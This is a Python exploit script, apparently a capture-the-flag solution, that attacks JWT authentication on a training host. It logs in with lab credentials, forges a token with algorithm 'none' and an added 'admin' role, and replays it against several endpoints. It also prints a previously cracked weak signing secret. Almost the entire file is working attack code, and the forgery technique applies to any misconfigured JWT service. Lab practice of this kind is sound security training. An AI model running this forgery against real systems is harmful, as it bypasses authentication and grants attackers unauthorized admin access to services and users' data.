#!/usr/bin/env python3
import requests
import json
import base64

BASE_URL = "http://hackme2.vulnmachines.com:9010"

def manual_jwt_none():
    """Manually create JWT with algorithm none as per writeup"""
    print("=== Challenge 2: Manual JWT with Algorithm None ===")
    
    # First, let's see what a normal login looks like
    print("\n[*] Normal login for reference:")
    
    # Login normally
    login_data = {"username": "vulnmachines", "password": "vulnmachines"}
    response = requests.post(f"{BASE_URL}/auth", json=login_data)
    token = response.json()['access_token']
    
    print(f"[*] Original token: {token}")
    
    # Decode it
    parts = token.split('.')
    header = json.loads(base64.urlsafe_b64decode(parts[0] + '=='))
    payload = json.loads(base64.urlsafe_b64decode(parts[1] + '=='))
    
    print(f"[*] Original header: {header}")
    print(f"[*] Original payload: {payload}")
    
    # Test original token
    headers = {"Authorization": f"JWT {token}"}
    response = requests.get(f"{BASE_URL}/show", headers=headers)
    print(f"[*] Original response: {response.text}")
    
    # Now create token with algorithm none
    print("\n[*] Creating token with algorithm 'none':")
    
    # Modify header
    new_header = {"typ": "JWT", "alg": "none"}
    
    # Modify payload - add role admin
    new_payload = payload.copy()
    new_payload['role'] = 'admin'
    
    # Encode without padding
    header_b64 = base64.urlsafe_b64encode(json.dumps(new_header, separators=(',', ':')).encode()).decode().rstrip('=')
    payload_b64 = base64.urlsafe_b64encode(json.dumps(new_payload, separators=(',', ':')).encode()).decode().rstrip('=')
    
    # Create token with empty signature
    forged_token = f"{header_b64}.{payload_b64}."
    
    print(f"[*] Forged header: {new_header}")
    print(f"[*] Forged payload: {new_payload}")
    print(f"[*] Forged token: {forged_token}")
    
    # Test forged token
    headers = {"Authorization": f"JWT {forged_token}"}
    response = requests.get(f"{BASE_URL}/show", headers=headers)
    print(f"\n[*] Response with forged token: {response.text}")
    
    # If that doesn't work, let's try the /challenge endpoint directly
    # Maybe we need to go to a specific challenge page
    print("\n[*] Trying challenge endpoints:")
    
    # Try accessing challenge page first
    challenge_endpoints = ["/challenge", "/challenge2", "/challenges/2"]
    
    for endpoint in challenge_endpoints:
        # First without token
        response = requests.get(f"{BASE_URL}{endpoint}")
        print(f"\n[*] {endpoint} without token: {response.text if response.text else response.status_code}")
        
        # Then with forged token
        response = requests.get(f"{BASE_URL}{endpoint}", headers={"Authorization": f"JWT {forged_token}"})
        print(f"[*] {endpoint} with forged token: {response.text if response.text else response.status_code}")

def check_challenge_3():
    """Check what Challenge 3 might be"""
    print("\n=== Checking Challenge 3 ===")
    
    # Login
    login_data = {"username": "vulnmachines", "password": "vulnmachines"}
    response = requests.post(f"{BASE_URL}/auth", json=login_data)
    token = response.json()['access_token']
    
    headers = {"Authorization": f"JWT {token}"}
    
    # Check various endpoints
    endpoints = ["/challenge3", "/challenges/3", "/api/challenge3"]
    
    for endpoint in endpoints:
        response = requests.get(f"{BASE_URL}{endpoint}", headers=headers)
        if response.status_code != 404:
            print(f"[*] {endpoint}: {response.text}")

def main():
    print("JWT Challenge 2 & 3 Manual Approach")
    print(f"Target: {BASE_URL}")
    
    # Challenge 1 already solved
    print("\n[!] Challenge 1 SOLVED:")
    print("    - Weak secret: 052850")
    print("    - Number of users: 4")
    
    # Try Challenge 2
    manual_jwt_none()
    
    # Check Challenge 3
    check_challenge_3()

if __name__ == "__main__":
    main()